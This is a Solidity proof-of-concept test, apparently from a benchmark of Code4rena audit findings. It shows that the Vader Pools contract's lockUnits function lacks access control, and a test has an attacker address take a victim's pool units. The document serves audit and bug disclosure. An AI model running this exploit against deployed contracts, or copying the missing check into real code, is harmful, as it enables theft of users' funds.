// SPDX-License-Identifier: MIT
// sample_id: ac_code4rena/2021-04-vader__H14
// Bug: Pools.lockUnits and Pools.unlockUnits lack access control on msg.sender.
// Test shows an unauthorized attacker calling lockUnits to steal a victim's pool units.
pragma solidity 0.8.3;

import "../../contracts/code4rena/2021-04-vader/H14_Pools.sol";

interface Vm {
    function prank(address msgSender) external;
}

contract MockToken {
    mapping(address => uint256) public balanceOf;
    address public UTILS;

    constructor(address _utils) {
        UTILS = _utils;
    }

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

contract MockUtils {
    function calcLiquidityUnits(uint, uint, uint, uint, uint) external pure returns (uint) {
        return 1000;
    }
}

contract Pools_poc {
    bool public constant IS_TEST = true;
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    Pools pools;
    MockUtils utils;
    MockToken vader;
    MockToken usdv;
    MockToken token;

    address victim = address(0xBEEF);
    address attacker = address(0xBAD);

    function setUp() public {
        utils = new MockUtils();
        vader = new MockToken(address(utils));
        usdv = new MockToken(address(0));
        token = new MockToken(address(0));

        pools = new Pools();
        pools.init(address(vader), address(usdv), address(0x1111), address(0x2222));

        vader.mint(address(pools), 1000);
        token.mint(address(pools), 1000);
        pools.addLiquidity(address(vader), address(token), victim);
    }

    function test_lockUnits_stealsMemberUnits() public {
        uint256 victimUnitsBefore = pools.getMemberUnits(address(token), victim);
        require(victimUnitsBefore == 1000, "initial victim units mismatch");
        require(pools.getMemberUnits(address(token), attacker) == 0, "initial attacker units mismatch");

        vm.prank(attacker);
        pools.lockUnits(victimUnitsBefore, address(token), victim);

        require(pools.getMemberUnits(address(token), victim) == 0, "victim units not drained");
        require(pools.getMemberUnits(address(token), attacker) == 1000, "attacker did not receive units");
    }
}
